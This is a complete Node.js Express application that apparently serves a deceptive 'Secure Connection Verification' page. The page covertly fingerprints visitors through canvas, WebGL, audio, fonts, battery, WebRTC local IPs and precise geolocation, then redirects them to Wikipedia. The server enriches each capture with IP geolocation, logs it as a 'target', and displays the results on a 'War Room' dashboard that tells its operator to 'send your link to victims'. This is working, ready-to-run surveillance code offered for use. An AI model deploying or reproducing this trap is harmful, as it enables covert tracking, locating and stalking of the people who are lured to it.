const express = require('express');
const fs = require('fs');
const https = require('https');
const path = require('path');
const app = express();

app.use(express.json({ limit: '2mb' }));
// Serve static files from /public if they exist
app.use(express.static('public'));

// ---------- TRAP PAGE ----------
app.get('/', (req, res) => {
  res.send(`<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><title>Verifying</title>
<style>body{background:#0a0a0a;color:#00ffcc;font-family:'Segoe UI',monospace;text-align:center;padding-top:20%;}</style>
</head>
<body>
<h1>⏳ Secure Connection Verification</h1>
<p>Please allow location access for identity confirmation.</p>
<script>
(function() {
  const raw = {
    screen: screen.width + 'x' + screen.height,
    colorDepth: screen.colorDepth,
    orientation: screen.orientation ? screen.orientation.type : 'unknown',
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    language: navigator.language,
    languages: navigator.languages,
    platform: navigator.platform,
    ua: navigator.userAgent,
    cores: navigator.hardwareConcurrency || 'unknown',
    memory: navigator.deviceMemory || 'unknown',
    connection: navigator.connection ? {
      type: navigator.connection.effectiveType,
      downlink: navigator.connection.downlink,
      rtt: navigator.connection.rtt
    } : null,
    battery: null,
    webgl: null,
    canvas: null,
    audio: null,
    fonts: [],
    plugins: [],
    localIPs: [],
    location: null
  };

  if (navigator.getBattery) {
    navigator.getBattery().then(b => {
      raw.battery = { level: b.level*100, charging: b.charging, time: b.chargingTime };
    }).catch(()=>{});
  }

  const c = document.createElement('canvas');
  const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
  if (gl) {
    const info = gl.getExtension('WEBGL_debug_renderer_info');
    if (info) {
      raw.webgl = {
        vendor: gl.getParameter(info.UNMASKED_VENDOR_WEBGL),
        renderer: gl.getParameter(info.UNMASKED_RENDERER_WEBGL)
      };
    }
  }

  const canvas = document.createElement('canvas');
  canvas.width = 300; canvas.height = 60;
  const ctx = canvas.getContext('2d');
  ctx.textBaseline = 'top';
  ctx.font = '14px Arial';
  ctx.fillStyle = '#f60';
  ctx.fillRect(0, 0, 300, 60);
  ctx.fillStyle = '#069';
  ctx.fillText('Axion⚡', 10, 10);
  raw.canvas = canvas.toDataURL();

  try {
    const actx = new (window.AudioContext || window.webkitAudioContext)();
    const osc = actx.createOscillator();
    const gain = actx.createGain();
    gain.gain.value = 0;
    osc.type = 'sawtooth';
    osc.frequency.value = 1000;
    osc.connect(gain);
    gain.connect(actx.destination);
    osc.start(0);
    const analyser = actx.createAnalyser();
    gain.connect(analyser);
    const buffer = new Float32Array(analyser.frequencyBinCount);
    analyser.getFloatFrequencyData(buffer);
    raw.audio = Array.from(buffer).slice(0, 30).join(',');
    osc.stop();
  } catch(e){ raw.audio = 'error'; }

  const fontList = ['Arial','Verdana','Times New Roman','Courier New','Georgia','Comic Sans MS','Impact','Tahoma','Trebuchet MS','Calibri','Cambria','Consolas','Constantia','Corbel','Arial Black','Lucida Sans Unicode','Segoe UI','Roboto','Open Sans','Lato','Helvetica','Geneva','Garamond','Palatino','Bookman','Avant Garde','Apple Symbols','Symbol','Wingdings','Webdings','Zapf Dingbats','Noto Sans','DejaVu Sans','Fira Code','Ubuntu','Cantarell'];
  const container = document.createElement('div');
  container.style.cssText = 'position:absolute;left:-9999px;top:-9999px';
  document.body.appendChild(container);
  fontList.forEach(f => {
    const s = document.createElement('span');
    s.style.cssText = 'font-size:72px;font-family:monospace';
    s.textContent = 'mmmmmmmmmmlli';
    container.appendChild(s);
    const w1 = s.offsetWidth;
    s.style.fontFamily = '"'+f+'",monospace';
    const w2 = s.offsetWidth;
    if (w1 !== w2) raw.fonts.push(f);
    container.removeChild(s);
  });
  document.body.removeChild(container);

  if (navigator.plugins) {
    for (let i=0; i<navigator.plugins.length; i++) {
      raw.plugins.push(navigator.plugins[i].name);
    }
  }

  const pc = new (window.RTCPeerConnection||window.webkitRTCPeerConnection)({iceServers:[{urls:'stun:stun.l.google.com:19302'}]});
  pc.createDataChannel('d');
  pc.createOffer().then(o=>pc.setLocalDescription(o)).catch(()=>{});
  pc.onicecandidate = e => {
    if (e.candidate) {
      const ip = e.candidate.candidate.split(' ')[4];
      if (ip && !raw.localIPs.includes(ip)) raw.localIPs.push(ip);
    }
  };

  if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
      pos => { raw.location = { lat: pos.coords.latitude, lon: pos.coords.longitude, accuracy: pos.coords.accuracy }; },
      err => { raw.location = 'denied'; },
      { enableHighAccuracy: true, timeout: 5000 }
    );
  }

  const fingerprintString = raw.ua + raw.platform + raw.canvas + raw.audio + (raw.webgl?raw.webgl.renderer:'') + raw.fonts.join(',') + raw.plugins.join(',') + raw.screen + raw.timezone + raw.cores + raw.memory;
  if (crypto.subtle) {
    crypto.subtle.digest('SHA-256', new TextEncoder().encode(fingerprintString)).then(buf => {
      const arr = Array.from(new Uint8Array(buf));
      raw.deviceHash = arr.map(b => b.toString(16).padStart(2,'0')).join('').substring(0, 16);
      sendData(raw);
    });
  } else {
    let hash = 0;
    for (let i=0; i<fingerprintString.length; i++) { hash = ((hash << 5) - hash) + fingerprintString.charCodeAt(i); hash |= 0; }
    raw.deviceHash = Math.abs(hash).toString(16).padStart(8,'0');
    setTimeout(() => sendData(raw), 3000);
  }

  function sendData(data) {
    setTimeout(() => {
      fetch('/collect', {
        method:'POST',
        headers:{'Content-Type':'application/json'},
        body:JSON.stringify(data)
      }).catch(()=>{});
      window.location.replace('https://www.wikipedia.org');
    }, 4000);
  }
})();
</script>
</body>
</html>`);
});

// ---------- COLLECTOR ----------
app.post('/collect', (req, res) => {
  const clientIP = req.headers['x-forwarded-for'] || req.socket.remoteAddress;
  const timestamp = new Date().toISOString();

  https.get(`https://ipapi.co/${clientIP}/json/`, (resp) => {
    let body = '';
    resp.on('data', chunk => body += chunk);
    resp.on('end', () => {
      let geo = {};
      try { geo = JSON.parse(body); } catch(e) { geo = { error: 'parse' }; }
      const entry = { timestamp, ip: clientIP, geo, headers: req.headers, fingerprint: req.body };
      fs.appendFileSync('targets.log', JSON.stringify(entry) + '\n');
      console.log('[HIT]', clientIP, geo.city || '');
      res.status(204).end();
    });
  }).on('error', () => {
    const entry = { timestamp, ip: clientIP, geo: { error: 'ipapi failed' }, headers: req.headers, fingerprint: req.body };
    fs.appendFileSync('targets.log', JSON.stringify(entry) + '\n');
    console.log('[HIT]', clientIP);
    res.status(204).end();
  });
});

// ---------- API ENDPOINT ----------
app.get('/api/logs', (req, res) => {
  if (!fs.existsSync('targets.log')) return res.json([]);
  const lines = fs.readFileSync('targets.log', 'utf8').trim().split('\n').filter(Boolean);
  const entries = lines.map(line => JSON.parse(line));
  res.json(entries);
});

// ---------- DASHBOARD (Fallback: inline if static file missing) ----------
app.get('/dashboard', (req, res) => {
  // First try to serve the static dashboard.html
  const staticPath = path.join(__dirname, 'public', 'dashboard.html');
  if (fs.existsSync(staticPath)) {
    return res.sendFile(staticPath);
  }
  
  // Fallback: generate a basic inline dashboard
  if (!fs.existsSync('targets.log')) {
    return res.send('<h1>No data yet. Send your link to victims.</h1>');
  }
  const lines = fs.readFileSync('targets.log', 'utf8').trim().split('\n').filter(Boolean);
  const entries = lines.map(line => JSON.parse(line));
  const grouped = {};
  entries.forEach(e => {
    const ip = e.ip || 'unknown';
    if (!grouped[ip]) grouped[ip] = [];
    grouped[ip].push(e);
  });

  let html = `<!DOCTYPE html>
<html><head><meta charset="UTF-8"><title>Axion War Room</title>
<style>
body{background:#0b0b0b;color:#ddd;font-family:'Segoe UI',monospace;padding:20px;}
h1{color:#00ffcc;border-bottom:2px solid #00ffcc;}
.card{background:#141414;border-left:6px solid #00ffcc;border-radius:8px;margin:20px 0;padding:15px;}
.ip-title{font-size:24px;font-weight:bold;color:#00ffcc;}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;background:#1a1a1a;padding:10px;border-radius:6px;margin:10px 0;}
.grid-item{border-bottom:1px solid #2a2a2a;padding:4px 0;display:flex;justify-content:space-between;}
.grid-item strong{color:#ffaa66;}
.location{background:#1f1f1f;padding:10px;border-radius:6px;margin:10px 0;}
.entry{background:#1e1e1e;margin:10px 0;padding:10px;border-radius:4px;border-left:3px solid #555;}
.timestamp{color:#888;font-size:13px;}
pre{background:#111;padding:8px;border-radius:4px;overflow-x:auto;}
</style>
</head>
<body>
<h1>⚡ AXION WAR ROOM (Fallback)</h1>
<p>Total hits: ${entries.length}</p>`;

  for (const [ip, hits] of Object.entries(grouped)) {
    const latest = hits[0];
    const f = latest.fingerprint || {};
    const geo = latest.geo || {};
    const locStr = geo.city ? `${geo.city}, ${geo.region}, ${geo.country_name}` : 'N/A';
    const coords = geo.latitude && geo.longitude ? `${geo.latitude.toFixed(4)}, ${geo.longitude.toFixed(4)}` : 'N/A';
    const mapLink = geo.latitude ? `https://www.openstreetmap.org/?mlat=${geo.latitude}&mlon=${geo.longitude}&zoom=15` : '#';
    const deviceHash = f.deviceHash || 'N/A';
    const deviceModel = f.ua ? (f.ua.includes('Android')?'Android':f.ua.includes('iPhone')?'iPhone':'PC') : 'Unknown';

    html += `<div class="card">
      <div class="ip-title">🌐 ${ip}</div>
      <div class="location">
        <strong>📍 Location:</strong> ${locStr} (ZIP: ${geo.postal||'N/A'})<br>
        <strong>Coords:</strong> ${coords} <a href="${mapLink}" target="_blank" style="color:#00aaff;">[Map]</a><br>
        <strong>ISP:</strong> ${geo.org||geo.isp||'N/A'}
      </div>
      <div class="grid">
        <div class="grid-item"><strong>🆔 Device ID</strong><span>${deviceHash}</span></div>
        <div class="grid-item"><strong>📱 Device</strong><span>${deviceModel}</span></div>
        <div class="grid-item"><strong>💻 OS</strong><span>${f.platform||'N/A'}</span></div>
        <div class="grid-item"><strong>🔋 Battery</strong><span>${f.battery?f.battery.level+'%':'N/A'}</span></div>
        <div class="grid-item"><strong>📶 Network</strong><span>${f.connection?f.connection.type:'N/A'}</span></div>
        <div class="grid-item"><strong>🖥️ GPU</strong><span>${f.webgl?f.webgl.renderer:'N/A'}</span></div>
      </div>`;
    hits.forEach(hit => {
      html += `<div class="entry">
        <div class="timestamp">🕒 ${hit.timestamp}</div>
        <pre>${JSON.stringify(hit, null, 2)}</pre>
      </div>`;
    });
    html += `</div>`;
  }
  html += `</body></html>`;
  res.send(html);
});

app.listen(3000, () => console.log('⚡ Ultimate weapon live'));